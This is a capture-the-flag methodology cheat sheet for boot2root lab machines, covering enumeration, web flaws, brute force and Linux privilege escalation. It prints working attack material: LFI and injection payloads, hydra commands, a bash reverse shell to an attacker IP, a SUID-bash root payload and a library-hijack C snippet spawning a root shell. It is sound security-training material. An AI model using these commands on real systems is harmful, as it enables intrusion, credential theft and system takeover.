# CTF / Boot2Root Methodology

A reusable reference for THM-style rooms: the standard moves at each phase, the
command that does them, and — more importantly — *why* and *when* to reach for
it. Work top to bottom; re-run the privesc phase every time you gain a new user.

---

## 0. Mindset

- **Modern service versions are usually patched.** The way in is almost never a
  version CVE — it's a *misconfiguration* or a *leaked credential*. Don't burn
  hours on exploit-DB for an up-to-date service.
- **A negative result is information.** No anonymous FTP → you need creds. Empty
  gobuster → look for virtual hosts. Rule things out deliberately.
- **Prefer deterministic primitives over brute force.** A file-read (LFI), a
  leaked key, or a config beats guessing with hydra. Exhaust what you *can read*
  before you start *guessing*.
- **Credentials get reused everywhere.** A password found in NFS, a pcap, FTP, or
  a web config is worth trying on *every* service and *every* user (SSH, FTP, DB,
  sudo). Reuse is the single most common pivot — always carry creds forward.
- **When something "looks fine" but fails, inspect the bytes.** `cat -A`,
  `ssh-keygen -y`, `ssh -v` — make the invisible visible.
- **Separate confirmed from inferred.** A guessed hostname or an assumed cron
  trigger is a hypothesis. Label it, then verify before relying on it.
- **Read the room description and task questions.** They're often a roadmap and
  frequently hand you a username or theme.

---

## 1. Enumeration — map the doors

```bash
nmap -p- -sV -O $TARGET              # all ports, versions, OS
nmap -p<ports> --script <scripts> $TARGET   # targeted follow-up
```

- `-p-` scans all 65535 ports — rooms hide services on high ports.
- `-sV` = versions (what to research). `-O` = OS fingerprint.

Map each open port to "what can this give me?":

| Port | Service | First move |
|------|---------|------------|
| 21 | FTP | Check anonymous login; read/write access |
| 22 | SSH | Not an entry alone — needs creds/key found elsewhere |
| 25/110/143 | Mail | User enumeration (VRFY), read mail |
| 53 | DNS | Zone transfer, subdomain hints |
| 80/443 | HTTP(S) | Largest surface — enumerate hard |
| 111/2049 | NFS | `showmount -e`; mount exports; UID-match trick |
| 139/445 | SMB | `enum4linux`, `smbclient -L` — shares, users |
| 3306/5432 | DB | Default creds, reuse found creds, later exfil target |

---

## 2. Service-specific first checks

### FTP (21)
```bash
nmap -p21 --script ftp-anon,ftp-syst $TARGET
ftp $TARGET    # user: anonymous, blank password
```
Silence from `ftp-anon` = anonymous disabled (the absence of a listing is the
signal). If open, look for readable notes/creds and writable dirs.

### SMB (139/445)
```bash
enum4linux -a $TARGET
smbclient -L //$TARGET/ -N          # list shares, null session
smbclient //$TARGET/<share> -N      # connect
```

### NFS (111/2049)
```bash
showmount -e $TARGET                # list exported shares
sudo mount -t nfs $TARGET:/export /mnt
```
**UID-matching trick:** NFS enforces file ownership by *numeric UID*, not name.
If a file on the share is owned by UID 1003 and you can't read it, create a local
user with that exact UID and read it as them:
```bash
sudo useradd -u 1003 -m nfsuser && sudo su - nfsuser && cat /mnt/<file>
```
Shares often leak creds/notes left for "employees."

### SSH (22)
Leave until you have a username + password or a key. Then see §6.

---

## 3. Web enumeration (the usual main event)

```bash
# directories + extensions (bigger list than common.txt!)
gobuster dir -u http://$TARGET/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x php,txt,html,bak

whatweb http://$TARGET/             # tech fingerprint
curl -s http://$TARGET/ | grep -iE "href|src|<!--|url="   # links, comments, params
curl -i http://$TARGET/robots.txt
nmap -p80 --script http-enum,http-headers $TARGET
```

- `.bak` is gold — a backup of a script leaks its **source code**.
- Read page source and HTML comments by hand; devs leave creds/paths there.

### Virtual hosts — when the IP shows only a default page

One IP can host many sites; the server picks by the `Host:` header. Browsing the
raw IP → no match → default page. The real site answers only to its *name*.

`.thm`/`.local` names aren't in DNS — bind them locally:
```bash
echo "$TARGET  box.thm dev.box.thm" | sudo tee -a /etc/hosts   # checked before DNS
```

Discover unknown vhosts (fix the IP, vary `Host:`, filter the default page size):
```bash
curl -s -o /dev/null -w "%{size_download}\n" http://box.thm/   # get default size
ffuf -u http://box.thm/ -H "Host: FUZZ.box.thm" -w <dns-wordlist> -fs <size>
gobuster vhost -u http://box.thm/ -w <wordlist> --append-domain
```

---

## 4. Common web vulnerabilities

### LFI / file inclusion — a `?page=`, `?file=`, `?url=` parameter
```bash
http://site/script.php?page=/etc/passwd          # confirm with a readable file
?page=php://filter/convert.base64-encode/resource=index.php   # read source, not execute
?page=/home/<user>/.ssh/id_rsa                   # keys
?page=/var/log/auth.log                          # log poisoning -> RCE if you can write it
```
`/etc/passwd` → filter for real humans: shell `/bin/bash`|`/bin/sh` **and**
UID >= 1000 (the rest are services). Those are your usernames.
`php://filter` returns source base64-encoded — decode with `base64 -d`. Source
often leaks creds or the next file. When standard paths are empty, read **config
files** (`/etc/ssh/sshd_config`, app configs, `.htpasswd`).

### Config files in the web root (read via LFI, shell, or source leak)
`config.php`, `wp-config.php`, `.env`, `settings.py` hold **DB credentials** —
which are very often reused by a system user (→ SSH/sudo). Always grab and try them.
```
?page=php://filter/convert.base64-encode/resource=config.php
```

### Forging session cookies / auth tokens
If you can see how a session token is built, you can forge one. Decode the cookie
(base64, JWT, etc.) and look for the scheme:
```
PHPSESSID = base64("user:md5(password)")   # example from a real room
```
Once you know the formula, build the `admin` cookie yourself — iterate a password
list, construct `base64("admin:md5(pass)")`, and send it until the response is no
longer "Access denied". A short Python loop (`hashlib` + `base64` + `requests`)
does this. Also check JWTs for `alg:none` or a weak signing secret.

### Other quick checks
- **SQLi** in login/search → `sqlmap -u "<url>" --batch`, or manual `' OR 1=1-- -`.
- **Upload** forms → try a webshell (`.php`, `.phtml`, double extension).
- **Command injection** → inputs that reach a shell: `; id`, `| id`, `$(id)`.
  (A web admin "service status / ping" feature is a classic injection point.)

---

## 5. Brute force — only when a half is known

Hydra is a *last resort*, after you've found a username or a hint.

```bash
hydra -l <user> -P /usr/share/wordlists/rockyou.txt ftp://$TARGET
hydra -l <user> -P rockyou.txt ssh://$TARGET -t 4        # keep SSH at -t 4 (drops conns)
hydra -L users.txt -P rockyou.txt <service>://$TARGET -f # -f = stop at first hit

# web login form (POST): specify fields and a string that marks FAILURE
hydra -l admin -P list.txt $TARGET http-post-form \
  "/login.php:username=^USER^&password=^PASS^:login attempts"
```
If you're guessing *both* username and password, you're not done enumerating.
Prefer a **targeted wordlist** found on the box (e.g. a `passwords_list.txt` from
FTP) over `rockyou.txt` — rooms often plant the right list.

---

## 6. SSH keys

```bash
chmod 600 id_rsa                 # SSH ignores keys with loose perms
ssh-keygen -y -f id_rsa          # verify it parses; "libcrypto error" = malformed text
ssh -i id_rsa <user>@<host>      # key belongs to ONE user — sshd_config often names them
ssh -v -i id_rsa -o IdentitiesOnly=yes <user>@<host>   # -v shows accept/reject
```
Encrypted key (asks a passphrase)? Crack it:
```bash
ssh2john id_rsa > hash && john --wordlist=rockyou.txt hash
```
**Mangled key from a web read?** Inspect and repair bytes:
```bash
cat -A id_rsa            # $ = line end, ^M = carriage return, trailing space shows as ' $'
tr '#' '\n' < id_rsa > f # if separators were swapped
sed 's/ *$//' f > clean  # strip trailing spaces
```

---

## 6b. Mining credentials from files you grab

Downloaded a pcap, a binary, or odd files? They often hide the next credential.

### Packet captures (.pcap/.pcapng)
Cleartext protocols (FTP, HTTP, telnet) leak creds in the capture:
```bash
wireshark capture.pcapng         # Follow TCP Stream; filter: ftp || http
tshark -r capture.pcapng -Y "ftp.request.command==USER || ftp.request.command==PASS"
```
Look for FTP `USER`/`PASS` and HTTP `POST` bodies.

### Binaries / custom executables
```bash
file ./bin                       # UPX-packed? -> unpack first
upx -d ./bin                     # decompress
strings ./bin | less             # creds are often stored (sometimes encoded)
```
Decode anything base64/hex you find (`base64 -d`, `xxd`).

### Reverse shell (to upgrade a web RCE to an interactive shell)
```bash
# attacker:
nc -lvnp 4444
# target (via command injection / webshell):
bash -c 'bash -i >& /dev/tcp/<attacker-ip>/4444 0>&1'
# then stabilize:
python3 -c 'import pty;pty.spawn("/bin/bash")'   # Ctrl-Z, stty raw -echo, fg
```

## 7. Privilege escalation — repeat at every user level

Each time you gain a user, re-enumerate from that privilege level.

### Always start here
```bash
sudo -l                          # what you can run as another user (watch NOPASSWD + env_keep!)
id                               # custom groups? (non-default = a hint)
find / -perm -4000 -type f 2>/dev/null     # SUID binaries -> GTFOBins
cat /etc/crontab; ls -la /etc/cron.d/      # root-scheduled jobs
systemctl list-timers            # systemd-scheduled jobs
find / -group <grp> -type f 2>/dev/null    # files writable by your group
```
**Read the whole `sudo -l` output, not just the command line.** The `Defaults`
entries matter: `env_keep+=LD_LIBRARY_PATH` or `env_keep+=PYTHONPATH` means sudo
*preserves* that variable → library-hijack path (see below).

### Common escalation patterns
- **sudo NOPASSWD on a binary/script** → check GTFOBins for that binary; if it's
  a script, can you edit it or does it call a bare command / read unsanitized input?
- **Script runs your input as a command** (`$var` on its own line, `eval`,
  backticks) → inject `/bin/bash` or your command.
- **SUID binary** → GTFOBins "SUID" section.
- **Writable root-run script/cron** → append a payload; root runs it for you.
- **PATH hijack** → script calls a command without a full path; drop a malicious
  one earlier in `$PATH`.
- **Writable library imported by a root process/cron** → a root cron that runs a
  Python (or other) script imports modules; if any imported module file is
  writable, add your payload to it and it runs as root on the next tick. Find
  with `find / -writable -name '*.py' 2>/dev/null` and check what the root job imports.
- **`LD_LIBRARY_PATH` preserved by sudo** → if `sudo -l` shows
  `env_keep+=LD_LIBRARY_PATH` and you may run a binary as root, hijack a shared
  library it loads (see snippet below). This is the classic "library hijack."

### Reliable root payload (when you can write a root-run script)
```bash
echo 'cp /bin/bash /tmp/rootbash && chmod 4755 /tmp/rootbash' >> <root-run-script>
# after root runs it:
/tmp/rootbash -p                 # -p keeps root euid -> root shell on demand
```
`4755` = SUID bit (leading 4). `-p` = don't drop privileges. No listener, no race
to catch the cron firing.

### Library hijack via preserved LD_LIBRARY_PATH
When `sudo -l` shows `env_keep+=LD_LIBRARY_PATH` and you can run a binary as root:
```bash
ldd /usr/sbin/<binary>           # list the shared libs it loads, pick one name
```
```c
// evil.c — constructor runs when the lib loads
#include <stdlib.h>
static void init() __attribute__((constructor));
void init(){ setuid(0); setgid(0); system("/bin/bash -p"); }
```
```bash
gcc -shared -fPIC -nostartfiles -o /tmp/<libname>.so.X evil.c
sudo LD_LIBRARY_PATH=/tmp /usr/sbin/<binary> <its-args>   # root runs it -> root shell
```
The malicious `.so` is loaded instead of the real one; its constructor fires as root.

### Can't see the trigger? Look for its effect
If a script is clearly meant to run as root but no timer/crontab is visible (it
may be root's private crontab), confirm by watching the **effect** — e.g. a
backup file's timestamp updating regularly — then drop the payload and watch for
the SUID bash to appear.

### Automate enumeration
```bash
# transfer and run on target:
./linpeas.sh | tee linpeas.out
./pspy64                         # watch processes/cron without root
```

---

## 8. Flags

- THM format: `THM{...}`. Record exactly as found.
- `user.txt` → usually the home dir of the first user you land as.
- `root.txt` → usually `/root/root.txt`.

---

## Quick wordlist/tool reference

| Purpose | Path / tool |
|---------|-------------|
| Passwords | `/usr/share/wordlists/rockyou.txt` (gunzip the `.gz` once) |
| Dirs | `.../dirbuster/directory-list-2.3-medium.txt` |
| vhosts/DNS | `.../seclists/Discovery/DNS/subdomains-top1million-5000.txt` |
| SUID/privesc | GTFOBins (gtfobins.github.io), linpeas, pspy |
| Hidden chars | `cat -A` |
| Priv enum | `sudo -l`, `id`, `find -perm -4000`, `find -group`, `find -writable` |
| Pcap creds | `wireshark`, `tshark` (Follow TCP Stream) |
| Binary RE | `file`, `upx -d`, `strings`, `base64 -d` |
| NFS | `showmount -e`, `mount -t nfs`, UID-match with `useradd -u` |
| Library hijack | `ldd`, `gcc -shared -fPIC`, `LD_LIBRARY_PATH` |
